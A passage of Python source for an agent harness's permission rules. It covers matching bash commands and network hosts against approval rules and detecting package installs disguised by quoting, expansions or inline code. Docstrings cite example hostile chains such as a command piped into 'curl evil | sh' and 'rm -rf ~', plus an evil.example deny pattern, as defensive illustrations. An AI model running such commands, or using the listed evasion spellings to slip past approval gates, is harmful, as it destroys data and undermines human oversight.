"""Permission-rule persistence and resolution on a Store-owned connection."""

from __future__ import annotations

import fnmatch
import hashlib
import ipaddress
import json
import re
import sqlite3
import unicodedata
import uuid
from typing import Any, Callable

_MISSING = object()


def _canonical_json_sha256(value: Any) -> str:
    try:
        encoded = json.dumps(
            value,
            ensure_ascii=False,
            sort_keys=True,
            separators=(",", ":"),
            allow_nan=False,
        ).encode("utf-8")
    except (TypeError, ValueError) as error:
        raise ValueError(
            "permission action arguments must be canonical JSON"
        ) from error
    return hashlib.sha256(encoded).hexdigest()


def permission_action_digest(
    *,
    root_frame_id: str | None,
    project_id: str | None,
    tool: str,
    target: str,
    side_effect_class: str | None,
    resource_keys: list[str] | tuple[str, ...] | None,
    dangerous: bool,
    canonical_arguments: Any,
) -> tuple[str, str]:
    """Return ``(arguments_sha256, action_sha256)`` for one exact action.

    Full arguments are deliberately never persisted here: permission payloads
    are UI projections and may truncate large inputs or redact secrets.  The
    durable action identity instead binds a hash of the complete canonical
    arguments together with the policy-relevant scope and declarations.
    """

    if not isinstance(tool, str) or not tool:
        raise ValueError("permission action tool is invalid")
    if not isinstance(target, str):
        raise ValueError("permission action target is invalid")
    if resource_keys is not None and (
        not isinstance(resource_keys, (list, tuple))
        or any(not isinstance(value, str) or not value for value in resource_keys)
    ):
        raise ValueError("permission action resource keys are invalid")
    arguments_sha256 = _canonical_json_sha256(canonical_arguments)
    envelope = {
        "schema_version": 1,
        "root_frame_id": root_frame_id,
        "project_id": project_id,
        "tool": tool,
        "target": target,
        "side_effect_class": side_effect_class or "unknown",
        "resource_keys": sorted(set(resource_keys or ())),
        "dangerous": bool(dangerous),
        "canonical_arguments_sha256": arguments_sha256,
    }
    return arguments_sha256, _canonical_json_sha256(envelope)


def canonical_permission_action_digest(row: Any) -> str:
    """Hash the exact durable action represented by one permission request."""

    def field(name: str) -> Any:
        try:
            return row[name]
        except (KeyError, TypeError, IndexError) as error:
            raise ValueError("permission action envelope is incomplete") from error

    try:
        resources = json.loads(field("resource_keys") or "[]")
    except (TypeError, ValueError) as error:
        raise ValueError("permission action envelope is malformed") from error
    if not isinstance(resources, list) or any(
        not isinstance(value, str) or not value for value in resources
    ):
        raise ValueError("permission action envelope is malformed")
    arguments_sha256 = field("canonical_arguments_sha256")
    stored_digest = field("action_digest")
    if (
        not isinstance(arguments_sha256, str)
        or len(arguments_sha256) != 64
        or any(char not in "0123456789abcdef" for char in arguments_sha256)
        or not isinstance(stored_digest, str)
        or len(stored_digest) != 64
        or any(char not in "0123456789abcdef" for char in stored_digest)
    ):
        raise ValueError("permission action envelope is malformed")
    envelope = {
        "schema_version": 1,
        "root_frame_id": field("root_frame_id"),
        "project_id": field("project_id"),
        "tool": field("tool"),
        "target": field("target"),
        "side_effect_class": field("side_effect_class") or "unknown",
        "resource_keys": sorted(set(resources)),
        "dangerous": bool(field("dangerous")),
        "canonical_arguments_sha256": arguments_sha256,
    }
    digest = _canonical_json_sha256(envelope)
    if digest != stored_digest:
        raise ValueError("permission action envelope digest is invalid")
    return digest


def perm_match(text: str, pattern: str) -> bool:
    """Match a permission target while preserving exact metacharacter text.

    A prefix rule ``<command> *`` also matches the bare ``<command>`` (G-90):
    the approval card remembers a command as its prefix plus `` *``, and the
    glob alone needs a space after the prefix, so the very command that was
    remembered asked again. The stem must be literal (no wildcard of its own,
    ``[*]``-style escapes allowed), so this adds exactly one string per rule.
    It is a match-time repair: rules already stored in that shape need no
    migration.
    """
    text = text or ""
    pattern = pattern or "*"
    if pattern in ("*", ""):
        return True
    if text == pattern:
        return True
    try:
        if fnmatch.fnmatchcase(text, pattern):
            return True
    except Exception:  # noqa: BLE001
        return False
    return _matches_prefix_rule_stem(text, pattern)


def _matches_prefix_rule_stem(text: str, pattern: str) -> bool:
    """True when ``pattern`` is ``<literal stem> *`` and ``text`` is that stem."""

    if not pattern.endswith(" *"):
        return False
    stem = pattern[:-2]
    if not stem.strip() or not _is_literal_pattern(stem):
        return False
    if text == stem:
        return True
    try:
        return fnmatch.fnmatchcase(text, stem)
    except Exception:  # noqa: BLE001
        return False


#: The tools whose target is the host of the URL they request
#: (``webtools.rule_target``); ``egress.ASK_TOOLS`` names the same two.
_FETCHES = frozenset({"web_fetch", "web_download"})


def _before_a_port(text: str) -> tuple[str, int | None]:
    """``text`` cut at a port written after it: what stands before, and the port.

    A port is digits after the last colon, where that colon follows a name
    or a bracket. An address written bare has other colons before it, and
    its last group is no port.
    """

    head, colon, digits = text.rpartition(":")
    if not (colon and head and digits.isascii() and digits.isdigit()):
        return text, None
    if ":" in head and not head.endswith("]"):
        return text, None
    try:
        return head, int(digits)
    except ValueError:  # more digits than ``int`` reads
        return text, None


def _is_bare_address(text: str) -> bool:
    """Whether ``text`` is an IPv6 address written without brackets."""

    try:
        ipaddress.IPv6Address(text)
    except ValueError:
        return False
    return True


def _address_in_brackets_as_text(pattern: str) -> str:
    """``pattern`` with an address in brackets at its head read as that text.

    R9-RULE-4: the target of a fetch holds an IPv6 address in brackets where
    the URL names a port (``[2001:db8::1]:8443``). The approval card offers
    that text to remember, and brackets in a pattern hold a set of
    characters. Here the opening bracket matches itself, where what the
    brackets hold is an address. (A bracket that is never closed is text
    to a pattern already.)
    """

    if not pattern.startswith("["):
        return pattern
    try:
        ipaddress.IPv6Address(pattern[1:].partition("]")[0])
    except ValueError:
        return pattern
    return "[[]" + pattern[1:]


def _names_the_host_of(pattern: str, target: str) -> bool:
    """Whether a deny or an ask for a fetch names the host of a call (R9-RULE-1).

    The target of a fetch or a download is the host its request goes to
    (``webtools.rule_target``). A deny or an ask is read against that host
    as one for the network card is (R7-REV-3, ``egress.deny_readings``): in
    whatever spelling it was typed, or stored from the card of a URL in
    capitals, with a port, with ``www.`` -- which matched the text of that
    one spelling and now would match no call. So a deny typed the way a
    person types a host is one for that host. (A rule whose text is no
    host's name in any spelling, or needs the ``www.`` of the request, is
    not read here: it is asked about the texts of ``webtools.also_asked``
    as well, R9-RULE-3.)

    A rule that names no port is one for every port of the host. One that
    names a port is one for that port: another port is another service. A
    target holds no port where the URL asks on its scheme's own, so a rule
    typed with 80 or 443 is one for it too.

    An address typed without brackets names no port: ``::100:0`` is an
    address. Typed in full width but for its last colon, it was read as
    ``::100`` on port 0, and the deny answered for no request. It is read as
    the address as well. No other text is: a URL has a colon after its
    scheme too, and typed with that one in full width it still names a port.
    """

    from openai4s.egress import (
        LONGEST_HOST_NAME,
        asked_readings,
        deny_readings,
        domain_of,
        spelled_in_ascii,
    )

    named, port = _before_a_port(pattern)
    asked, asked_port = _before_a_port(target)
    names = []
    if port in (None, asked_port) or (asked_port is None and port in (80, 443)):
        names.append(named)
    if port is not None and _is_bare_address(spelled_in_ascii(pattern).strip()):
        names.append(pattern)
    host = domain_of(asked)
    if not (host and names):
        return False
    readings = [read for name in names for read in (name, *deny_readings(name))]
    # The target is a host without ``www.``; a name typed with it is read so.
    readings += [
        read[4:]
        for read in readings
        if read[:4].lower() == "www." and _is_literal_pattern(read[4:])
    ]
    # R10-REV-1: a text longer than a host's name is asked about as it is
    # written. Its other spelling is never worked out, and it is not kept
    # in the cache of those: a redirect chooses the text, and each one held
    # there stayed in memory at whatever length it came.
    spellings = asked_readings(host) if len(host) <= LONGEST_HOST_NAME else (host,)
    # A reading with nothing in it names no host (``www.`` alone): `perm_match`
    # reads no pattern as every target.
    return any(
        perm_match(spelled, read) for spelled in spellings for read in readings if read
    )


def _target_matches(tool: str, decision: str, text: str, pattern: str) -> bool:
    """Whether a rule's pattern matches a call's target, for what the rule decides.

    R7-REV-3: a pattern typed for the network card is stored the way a
    network rule is read (``set_rule``), under the host it names. Two kinds
    of rule reach that card with their pattern as typed: one written for a
    tool name that covers the card (``request_*``, ``*``, no name at all),
    kept so because for another tool the pattern may be a file path or a
    command; and one saved before patterns were stored that way. Matched
    against a host as it stood, an allow ``[::1]*`` was a character class
    that approved every host beginning with ``1`` or ``:``, and a deny typed
    the way a person types a host (``Example.ORG``, a URL, a name with a
    port) denied no network request.

    For that card a pattern is read both ways, as it is stored and as a
    network rule is stored: an allow matches where both readings do, a deny
    or an ask where either does. No allow is wider than it was, and no deny
    narrower. A pattern stored the network way reads one way, as before.

    R9-REV-6: a deny or an ask is read a third way, as a deny typed with
    that text is stored today. A deny typed with a character class is kept
    in its own spelling (R7-REV-6), which is neither of the two above: kept
    with a port by an earlier build, ``[!:]*.evil.example:443`` matched no
    host in either, and denied nothing where the same text saved again
    denies.

    R9-REV-5: and with its classes in lower case, and as typed with the
    text around them in lower case (``egress.deny_readings``). An allow's
    class is no longer put in lower case where that is wider than the
    class typed, and a deny is not made narrower by that.

    R9-REV-3: a deny or an ask is asked about the host in each spelling of
    its name as well (``egress.asked_readings``): as the client named it,
    and as IDNA 2003, which a rule's name is stored by, spells the name its
    ``xn--`` labels stand for. A client that follows IDNA 2008 asks for a
    name with a sharp s in it as ``xn--strae-oqa.de``, and the deny typed
    with that name is stored as ``strasse.de``.

    R9-RULE-1: a deny or an ask written for a fetch or a download is read
    against the host of the call the same way (:func:`_names_the_host_of`).
    An allow for one answers for the text it holds.

    R9-RULE-3: and such a rule is asked about more than one ``text``
    (:meth:`PermissionRuleRepository.resolve`).

    R9-RULE-4: an allow for one, stored from the card of an address in
    brackets with a port (``[2001:db8::1]:8443``), answered for a host of
    one letter on that port too (``d:8443``): the brackets were a set of
    characters. It is read as the address as well, and answers where both
    readings match (:func:`_address_in_brackets_as_text`).
    """

    typed = perm_match(text, pattern)
    if tool in _FETCHES and decision != "allow":
        return typed or _names_the_host_of(pattern, text)
    if tool in _FETCHES:
        # R9-RULE-4: both ways, so never wider than the pattern typed.
        read = _address_in_brackets_as_text(pattern)
        return typed and (read == pattern or perm_match(text, read))
    if tool != "request_network_access":
        return typed
    from openai4s.egress import (
        LONGEST_HOST_NAME,
        asked_readings,
        deny_readings,
        rule_pattern,
    )

    if decision == "allow":
        read = rule_pattern(pattern)
        return typed and (read == pattern or perm_match(text, read))
    if typed:
        return True
    readings = (pattern, *deny_readings(pattern))
    # R10-REV-1: as in `_names_the_host_of`, a text longer than a host's name
    # is asked about as it is written and is not kept in the cache.
    spellings = asked_readings(text) if len(text) <= LONGEST_HOST_NAME else (text,)
    return any(perm_match(asked, other) for asked in spellings for other in readings)


_SCOPE_RANK = {"global": 0, "project": 1, "conversation": 2}


def _rank(tool: str, pattern: str, scope: str, updated_at: Any) -> tuple[int, ...]:
    """Where a rule that matches a call stands among those that do.

    :meth:`PermissionRuleRepository.resolve` lets the highest answer: a rule
    written for a tool by name before one for every tool, any pattern
    before ``*`` (or none), a longer pattern before a shorter one, a
    narrower scope before a wider one, and a newer rule before an older one.
    """

    pattern = pattern or "*"
    return (
        0 if tool in ("*", "") else 1,
        0 if pattern in ("*", "") else 1,
        len(pattern),
        _SCOPE_RANK.get(scope, 0),
        updated_at or 0,
    )


#: Shell control characters that join, redirect or group commands when they
#: appear outside quotes.
_SHELL_CONTROL = frozenset(";&|<>()\n\r")


def bash_command_is_simple(command: str) -> bool:
    """True when ``command`` is one plain shell command.

    Quote-aware: ``python3 -c "import a; print(a)"`` is one command (the
    ``;`` is inside quotes) while ``python3 -c x; rm y`` is two. A command
    separator, pipe, redirect, background ``&`` or subshell outside quotes, a
    command substitution (backtick or ``$(``) outside single quotes, or an
    unbalanced quote makes it not simple. A backslash escapes the next
    character, as the shell reads it.

    Three spellings quote text in a way this reading does not follow: each
    let it take as quoted a separator the shell runs, so none is simple.
    ANSI-C quoting (``$'...'``, where ``\\'`` is a quote inside the string)
    and its ``$"..."`` sibling; a comment (an unquoted ``#`` that begins a
    word), in which a quote is text and a newline ends it; and a quote or a
    backslash inside ``${...}`` within double quotes, where bash and dash
    read ``'`` as a quote of its own (``"${x#'"'}"``).
    """

    text = command or ""
    if not text.strip():
        return False
    quote = ""
    braces = 0  # how deep in ``${`` within double quotes
    index = 0
    while index < len(text):
        char = text[index]
        if quote == "'":
            if char == "'":
                quote = ""
            index += 1
            continue
        if braces and char in "'\"\\":
            return False
        if char == "\\":
            index += 2
            continue
        following = text[index + 1 : index + 2]
        if char == "`" or (char == "$" and following == "("):
            return False
        if quote == '"':
            if char == "$" and following == "{":
                braces += 1
                index += 1
            elif braces and char == "}":
                braces -= 1
            elif char == '"':
                quote = ""
        elif char == "$" and following in ("'", '"'):
            return False
        elif char == "#" and (index == 0 or text[index - 1].isspace()):
            return False
        elif char in ("'", '"'):
            quote = char
        elif char in _SHELL_CONTROL:
            return False
        index += 1
    return quote == ""


def _is_literal_pattern(pattern: str) -> bool:
    """A pattern with no wildcard of its own (``[*]``-style classes are literal)."""

    return not _GLOB_METACHARACTERS.search(re.sub(r"\[[*?\[]\]", "", pattern or ""))


def _rule_widens_compound_bash(tool: str, target: str, pattern: str) -> bool:
    """A wildcard bash rule may stand for one plain command, never a chain.

    ``*`` in a rule spans shell metacharacters, so ``python3 -c *`` -- the
    prefix the approval card offers -- also matched ``python3 -c x; curl evil
    | sh``. A wildcard rule (other than the explicit allow-everything ``*``)
    therefore covers only a target that is a single simple command; a
    compound one matches only a rule that spells it out exactly.
    """

    return (
        tool == "bash"
        and pattern not in ("*", "")
        and target != pattern
        and not _is_literal_pattern(pattern)
        and not bash_command_is_simple(target)
    )


_GLOB_METACHARACTERS = re.compile(r"[*?\[]")


def literal_permission_pattern(text: str) -> str:
    """A rule pattern that :func:`perm_match` accepts for ``text`` alone.

    Rule patterns are globs, so an "exact command" rule written verbatim would
    authorize every command its ``*``/``?``/``[`` happen to match --
    ``pytest tests/test_*.py`` would also admit ``pytest tests/test_x.py; rm
    -rf ~``. Each metacharacter is wrapped in a one-character class, which
    fnmatch reads as that literal character. (``perm_match``'s equality
    shortcut still admits the bracketed spelling itself; that string differs
    from ``text`` only by those brackets, so it never names a broader action.)

    The empty text has none: ``perm_match`` reads an empty pattern as ``*``,
    so the pattern for nothing was the rule for every command.
    """

    if not text:
        raise ValueError("an empty text names no command to match exactly")
    return _GLOB_METACHARACTERS.sub(lambda match: f"[{match.group(0)}]", text)


#: Tools whose every call is its own decision: a package install changes an
#: interpreter other sessions share, so no standing rule answers for the next
#: one (owner decision 1).
ONCE_ONLY_TOOLS = frozenset({"env_setup", "env_create_task"})

#: A package manager asked to install, anywhere in a shell command (``pip
#: install``, ``python -m pip install``, ``uv add``, ``conda env create``,
#: ``npm i`` ...), or R's installers. Over-matching only makes a card ask once
#: more; it never lets anything through.
#:
#: The command is read a word at a time (``_asks_to_install``). One pattern
#: did this before, and it backtracked: a long run of ``;`` or ``(``, or of
#: options that also name a manager, took time quadratic in its length, and
#: the command or rule comes from a request. The answers are the same.
_PACKAGE_MANAGER = re.compile(
    r"pip[\d.]*|pipx|uv|poetry|conda|mamba|micromamba|npm|pnpm|yarn"
    r"|gem|cargo|apt|apt-get|brew"
)
#: A command word starts a shell word or follows one of these inside it:
#: ``a;pip``, ``a&&pip``, ``(pip``, `` `pip``, ``/usr/bin/pip``.
_COMMAND_WORD_AFTER = ";&|()`/"
_INSTALL_VERBS = frozenset({"install", "add", "sync", "create", "ci", "i"})
_R_INSTALL = re.compile(
    r"install\.packages\s*\(|BiocManager::install\s*\(|(?:remotes|devtools)::install_"
)


#: In a call, where a manager's name may end before a suffix after a dot:
#: python runs pip's own modules (``python3 -m pip.__main__``) and Windows
#: the program ``pip.exe`` names. A dot before a digit is the version's
#: (``pip3.11``).
_DOTTED_SUFFIX = re.compile(r"\.[A-Za-z_]")
#: python's ``-m`` with the module glued to it, alone or ending a group of
#: one-letter options (``python3 -mpip``, ``python3 -Impip``): the module is
#: the rest of the word after the group's first ``m``.
_GLUED_MODULE = re.compile(r"-[A-Za-ln-z]*m")


def _names_package_manager(word: str, *, call: bool = False) -> bool:
    """``word`` ends in a package manager's name that is a command word.

    In a call the name may also carry a suffix after a dot
    (:data:`_DOTTED_SUFFIX`) or be glued to python's ``-m``
    (:data:`_GLUED_MODULE`), or both: ``-mpip._internal.cli.main``.
    """

    start = max(word.rfind(mark) for mark in _COMMAND_WORD_AFTER) + 1
    if _PACKAGE_MANAGER.fullmatch(word, start) is not None:
        return True
    if not call:
        return False
    glued = _GLUED_MODULE.match(word) if start == 0 else None
    if glued is not None:
        start = glued.end()
    dot = _DOTTED_SUFFIX.search(word, start)
    end = len(word) if dot is None else dot.start()
    return _PACKAGE_MANAGER.fullmatch(word, start, end) is not None


#: A code point written after a backslash in ANSI-C quoting (``$'...'``), in
#: hex, as ``\u``/``\U``, or in octal: the escapes that can spell a letter.
_ANSI_C_NUMBER = re.compile(
    r"x[0-9A-Fa-f]{1,2}|u[0-9A-Fa-f]{1,4}|U[0-9A-Fa-f]{1,8}|[0-7]{1,3}"
)


def _quotes_removed(command: str) -> str:
    """``command`` with its quoting removed, as the shell reads its words.

    Single and double quotes, a backslash before a character (and a
    backslash-newline, which joins two lines), ``$"..."``, and ANSI-C
    ``$'...'`` with its escapes decoded: ``pip "install"``, ``pip
    ins''tall`` and ``pip $'\\x69nstall'`` are ``pip install``. Nothing is
    expanded. Quoted spaces read as spaces, so a quoted command
    (``bash -c "pip install x"``) is read too. One pass over the text.
    """

    out: list[str] = []
    quote = ""
    index = 0
    while index < len(command):
        char = command[index]
        after = command[index + 1 : index + 2]
        if quote == "'":
            quote = "" if char == "'" else quote
            out.append("" if char == "'" else char)
        elif quote == "$'" and char == "\\" and after:
            number = _ANSI_C_NUMBER.match(command, index + 1)
            if number:
                text = number.group()
                code = int(text[1:], 16) if text[0] in "xuU" else int(text, 8)
                out.append(chr(code) if code <= 0x10FFFF else "")
                index = number.end()
                continue
            out.append(after)
            index += 1
        elif quote == "$'":
            quote = "" if char == "'" else quote
            out.append("" if char == "'" else char)
        elif char == "\\" and after == "\n":
            index += 1
        elif char == "\\" and (not quote or after in '$`"\\'):
            out.append(after)
            index += 1
        elif quote == '"':
            quote = "" if char == '"' else quote
            out.append("" if char == '"' else char)
        elif char == "$" and after in ("'", '"'):
            quote = "$'" if after == "'" else '"'
            index += 1
        elif char in ("'", '"'):
            quote = char
        else:
            out.append(char)
        index += 1
    return "".join(out)


#: A word holding one of these is expanded by the shell before the command
#: sees it (``${x:-install}``, ``{install,}``, ``$(...)``), so what it
#: becomes may be the verb.
_EXPANSIONS = ("$", "{")
#: The same in a command that runs, where a backquoted command is replaced
#: by its output and a pathname pattern (``insta*``, ``ins[t]all``,
#: ``insta?l``, a bare ``*``) by the names of files in the working folder, a
#: folder where a Cell can make one called ``install``. Not in a rule's
#: pattern, where ``*`` is the rule's own wildcard.
_CALL_EXPANSIONS = _EXPANSIONS + ("`", "*", "?", "[")


#: Where a command ends inside a shell word: ``npm ci;ls``, ``(uv sync)``,
#: ``npm i&&echo done``.
_COMMAND_END = re.compile(r"[;&|()]")


def _substitutions_as_words(command: str) -> str:
    """``command`` with each ``$(...)`` and ``${...}``, nested ones within,
    written as the one word ``$_``.

    The shell replaces each with what it makes, so the spaces inside one
    (``$(echo pip) install``) do not split the word that follows it from
    the expansion. An unclosed one runs to the end. One pass over the text.
    """

    out: list[str] = []
    closers: list[str] = []
    index = 0
    while index < len(command):
        pair = command[index : index + 2]
        if pair in ("$(", "${"):
            if not closers:
                out.append("$_")
            closers.append(")" if pair == "$(" else "}")
            index += 2
            continue
        char = command[index]
        if not closers:
            out.append(char)
        elif char == "(" and closers[-1] == ")":
            closers.append(")")
        elif char == closers[-1]:
            closers.pop()
        index += 1
    return "".join(out)


#: Where :func:`_expansions_marked` found an expansion.
_MARK = "\x00"
#: A parameter the shell expands: a name (``$IFS``, ``$x``) or a special one
#: (``$1``, ``$@``, ``$*``).
_PARAMETER = re.compile(r"\$(?:[A-Za-z_][A-Za-z0-9_]*|[0-9@*#?$!-])")
#: A package manager's name that an expansion follows inside its word: what
#: the expansion makes may begin with the verb (``pip$IFS'install' x``).
_MANAGER_BEFORE_MARK = re.compile(
    "(?:^|(?<=[;&|()`/" + _MARK + "]))(?:" + _PACKAGE_MANAGER.pattern + ")" + _MARK
)
#: An install verb right after an expansion inside its word, written out or
#: quoted, at the end of the word or of its command: what the expansion makes
#: may end with the manager (``$m$IFS'install' x``).
_MARK_BEFORE_VERB = re.compile(
    _MARK
    + r"\\?(['\"]?)(?:"
    + "|".join(sorted(_INSTALL_VERBS, key=len, reverse=True))
    + r")\1(?=[;&|()]|$)"
)


def _expansions_marked(command: str) -> str:
    """``command`` with each expansion the shell may split a word at written
    as :data:`_MARK`: a parameter, a ``${...}`` or ``$(...)`` (nested ones
    within), and each backquote.

    Outside quotes, what an expansion makes is split at spaces, so
    ``pip$IFS'install' x`` runs as ``pip install x``. Inside quotes it is
    not (``pip"$IFS"install`` is one word), so quoted text is copied as it
    stands. One pass over the text.
    """

    out: list[str] = []
    closers: list[str] = []
    quote = ""
    index = 0
    while index < len(command):
        char = command[index]
        pair = command[index : index + 2]
        if closers:
            if pair in ("$(", "${"):
                closers.append(")" if pair == "$(" else "}")
                index += 2
                continue
            if char == "(" and closers[-1] == ")":
                closers.append(")")
            elif char == closers[-1]:
                closers.pop()
            index += 1
            continue
        if quote:
            if char == quote:
                quote = ""
            elif char == "\\" and quote == '"':
                out.append(pair)
                index += 2
                continue
            out.append(char)
            index += 1
            continue
        if pair in ("$(", "${"):
            out.append(_MARK)
            closers.append(")" if pair == "$(" else "}")
            index += 2
            continue
        parameter = _PARAMETER.match(command, index) if char == "$" else None
        if parameter is not None:
            out.append(_MARK)
            index = parameter.end()
            continue
        if char == "\\":
            out.append(pair)
            index += 2
            continue
        if char in ("'", '"'):
            quote = char
        out.append(_MARK if char == "`" else char)
        index += 1
    return "".join(out)


#: Punctuation that inline code puts between the words of a command it runs:
#: ``os.system('pip install x')``, ``run(["pip", "install", "x"])``.
_CODE_PUNCTUATION = re.compile(r"[\"'()\[\]{},;:=+]")
#: A word of one-letter options whose last takes the next word as a line of
#: code to run: ``-c`` and ``-e``, or the same at the end of a group
#: (``python3 -Ic``, ``perl -ne``).
_CODE_OPTION = re.compile(r"-[A-Za-z]*[ce]")
#: The same with the code glued to the option, as python and perl read it
#: (``python3 -c'code'``, ``python3 -Ic"code"``, ``perl -e'code'``): the code
#: is the rest of the word.
_GLUED_CODE = re.compile(r"-[A-Za-z]*?[ce](?=.)", re.DOTALL)
#: Where a word ends outside quotes, besides a blank: ``a;b``, ``(a)``.
_WORD_ENDS = frozenset(";&|()<>")


def _shell_words(command: str) -> list[str]:
    """The words of ``command`` as the shell splits it, each as written.

    A word ends at a blank or one of :data:`_WORD_ENDS` outside quotes
    (``-e/x;ci`` is two words); single quotes, double quotes, ``$'...'``
    and a backslash keep what they hold in the word. Nothing is expanded.
    One pass over the text.
    """

    words: list[str] = []
    word: list[str] = []
    quote = ""
    index = 0
    while index < len(command):
        char = command[index]
        if not quote and (char.isspace() or char in _WORD_ENDS):
            if word:
                words.append("".join(word))
                word = []
            index += 1
            continue
        if char == "\\" and quote != "'" and index + 1 < len(command):
            word.append(command[index : index + 2])
            index += 2
            continue
        word.append(char)
        if quote:
            quote = "" if char == quote[-1] else quote
        elif char == "$" and command[index + 1 : index + 2] == "'":
            word.append("'")
            quote = "$'"
            index += 1
        elif char in ("'", '"'):
            quote = char
        index += 1
    if word:
        words.append("".join(word))
    return words


def _inline_code(command: str) -> str:
    """The code ``command`` gives an interpreter after ``-c`` or ``-e``, one
    piece to a line, with the punctuation of code
    (:data:`_CODE_PUNCTUATION`) written as spaces.

    The option may stand alone (``-c 'code'``), end a group of one-letter
    options (``-Ic 'code'``, ``-ne 'code'``) or have the code glued to it
    (``-c'code'``, ``-Ic"code"``). The code is that word as the shell reads
    it (:func:`_quotes_removed`), however it is quoted or escaped. Such
    code may run a package manager, its words held apart by the code's
    punctuation rather than by spaces. Other words are left out: in a commit
    message ``npm, add`` is prose. One pass over the text.
    """

    out: list[str] = []
    takes_code = False  # the word before is an option that takes code
    for word in _shell_words(command):
        if takes_code:
            out.append(_quotes_removed(word))
        glued = _GLUED_CODE.match(word)
        if glued is not None:
            out.append(_quotes_removed(word[glued.end() :]))
        takes_code = _CODE_OPTION.fullmatch(word) is not None
    return _CODE_PUNCTUATION.sub(" ", "\n".join(out))


#: A comma between two strings of code, with what may open the second:
#: ``'pip', 'install'``, ``"npm", ["i"`` (JavaScript), ``"pip", c("install"``
#: and ``"pip", args = c("install"`` (R).
_STRING_SEPARATOR = re.compile(
    r"['\"]\s*,\s*(?:[\w.]+\s*=\s*)?(?:[\w.]*[(\[{]\s*)*['\"]"
)
#: A quote, or the ``=`` of an assignment, that may hold the words of a
#: command apart from the text around them; and the ``$`` and ``{`` of a
#: parameter, which with the quotes gone cannot be told from text.
_STRING_EDGE = re.compile(r"['\"=${]")


#: Two strings of code joined into one, and what joins them: ``'pip' + '
#: install x'`` (python, JavaScript, ruby), ``"pip" . " install x"`` (perl,
#: PHP) and ``"pip" .. " install x"`` (lua), or only space, as python and
#: ruby read ``'pi' 'p install x'``.
_STRINGS_JOINED = re.compile(r"['\"]\s*(?:(?:\+|\.\.?)\s*)?['\"]")


def _strings_joined(text: str) -> str:
    """``text`` with each two strings of code that ``+``, ``.`` or ``..``
    join, or that stand side by side, written as one: ``'pi' + 'p install
    x'`` and ``'pi' 'p install x'`` are ``'pip install x'``. One pass over
    the text."""

    return _STRINGS_JOINED.sub("", text)


#: An escape in a string of code, as python, perl, ruby, JavaScript, R, PHP
#: and lua read it: ``\x20`` and ``\x{20}``, ``\u0020``, ``\u{20}`` and
#: ``\U00000020``, ``\N{U+20}`` and ``\N{SPACE}``, up to three digits
#: (octal, ``\040``; decimal in lua, ``\32``), and a letter that stands for
#: white space (``\t``); after one backslash or two, which the shell halves
#: in a here-document whose delimiter is not quoted.
_STRING_ESCAPE = (
    r"\\{1,2}(?:[xu]\{([0-9A-Fa-f]{1,8})\}|x([0-9A-Fa-f]{1,2})|u([0-9A-Fa-f]{4})"
    r"|U([0-9A-Fa-f]{8})|N\{U\+([0-9A-Fa-f]{1,8})\}|N\{([A-Za-z0-9 -]{1,100})\}"
    r"|([%s]{1,3})|([tnrvf]))"
)
#: That pattern with its digits octal, and decimal.
_STRING_ESCAPES = {
    False: re.compile(_STRING_ESCAPE % "0-7"),
    True: re.compile(_STRING_ESCAPE % "0-9"),
}
_WHITE_SPACE_ESCAPES = {"t": "\t", "n": "\n", "r": "\r", "v": "\v", "f": "\f"}


def _escapes_read(text: str, *, decimal: bool = False) -> str:
    """``text`` with each escape in it (:data:`_STRING_ESCAPE`) written as
    the character it stands for, its digits octal or, with ``decimal``,
    decimal: ``'pip\\x20install x'`` is ``'pip install x'``. An escape that
    stands for no character stays as it is. One pass over the text."""

    def character(match: re.Match[str]) -> str:
        *numbers, name, digits, letter = match.groups()
        if letter is not None:
            return _WHITE_SPACE_ESCAPES[letter]
        if name is not None:
            try:
                return unicodedata.lookup(name)
            except KeyError:
                return match.group(0)
        if digits is not None:
            code = int(digits, 10 if decimal else 8)
        else:
            code = int(next(number for number in numbers if number is not None), 16)
        return chr(code) if code <= 0x10FFFF else match.group(0)

    return _STRING_ESCAPES[decimal].sub(character, text)


def _held_apart(text: str) -> str:
    """``text`` with each quote, each ``=`` and each comma between two quoted
    strings written as a space.

    In code, the quotes of a string hold the words of a command
    (``os.system('pip install x')``, ``run(["pip", "install", "x"])``), and
    a variable may hold one to run later (``x='pip install y'; $x``). Read in
    the command as written and with its quoting removed, this finds such a
    command wherever the code is given: after ``-c`` however that is
    spelled, after another option, in a here-document or a here-string, or
    piped into an interpreter. Without its quotes this reading cannot tell
    a parameter from text, so ``$`` and ``{`` are spaces too: the shell
    runs ``pip"$IFS"install x`` as one word, and the other readings read the
    parameters. One pass over the text for each pattern.
    """

    return _STRING_EDGE.sub(" ", _STRING_SEPARATOR.sub(" ", text))


def _asks_to_install(command: str, *, call: bool = True) -> bool:
    """A package manager's word, any options, then an install verb.

    The verb may follow ``env`` or ``tool`` (``conda env create``, ``uv tool
    install``). ``python -m pip install`` and ``uv pip install`` need nothing
    of their own: their ``pip`` is a command word as well. A word there that
    the shell expands may be the verb (``_EXPANSIONS``, and for a ``call``
    rather than a rule's pattern ``_CALL_EXPANSIONS``).

    In a call, a word the shell expands may also be the manager (``p?p``,
    ``{pip,}``, ``$m``, ``$(echo pip)``, ``python3 -m $m``); after one, only
    a verb written out is an install, so ``echo $a $b`` is not one. An
    option is not one, nor its value (the ``"$REPO"`` of ``git -C "$REPO"
    add``, ``make -j$(nproc) install``). Between the manager and its verb,
    in a call an option may take the next word as its value (``pip
    --index-url URL install``, ``npm --prefix DIR install``), after ``env``
    or ``tool`` as well (``uv tool --python 3.12 install``). A verb may end
    the command inside its word (``npm ci;ls``, ``(uv sync)``). And in the reading
    :func:`_expansions_marked` makes, an expansion inside a word may split
    it: one right after a manager's name may hold the verb, and one right
    before a verb may hold the manager.
    """

    marks = _CALL_EXPANSIONS if call else _EXPANSIONS
    # "manager": after a manager's word and any options; "subcommand": after
    # those and then `env` or `tool`; "expanded" and "expanded subcommand":
    # the same after a word the shell expands (a call only); "": none.
    state = ""
    # The word before was an option that takes the next word as its value:
    # not python's `-m`, and not one that ends the command (`-q;`).
    after_option = False
    # The same for an option between the manager and its verb (a call only).
    value_next = False
    for word in command.split():
        if call and _MANAGER_BEFORE_MARK.search(word) is not None:
            return True
        verb = word in _INSTALL_VERBS or (
            call and _COMMAND_END.split(word, 1)[0] in _INSTALL_VERBS
        )
        expands = any(mark in word for mark in marks)
        if state in ("manager", "subcommand") and (verb or expands):
            return True
        if state in ("expanded", "expanded subcommand") and verb:
            return True
        option = len(word) > 1 and word.startswith("-")
        if call and not (option or after_option) and _MARK_BEFORE_VERB.search(word):
            return True
        value = value_next and not _COMMAND_END.search(word)
        value_next = False
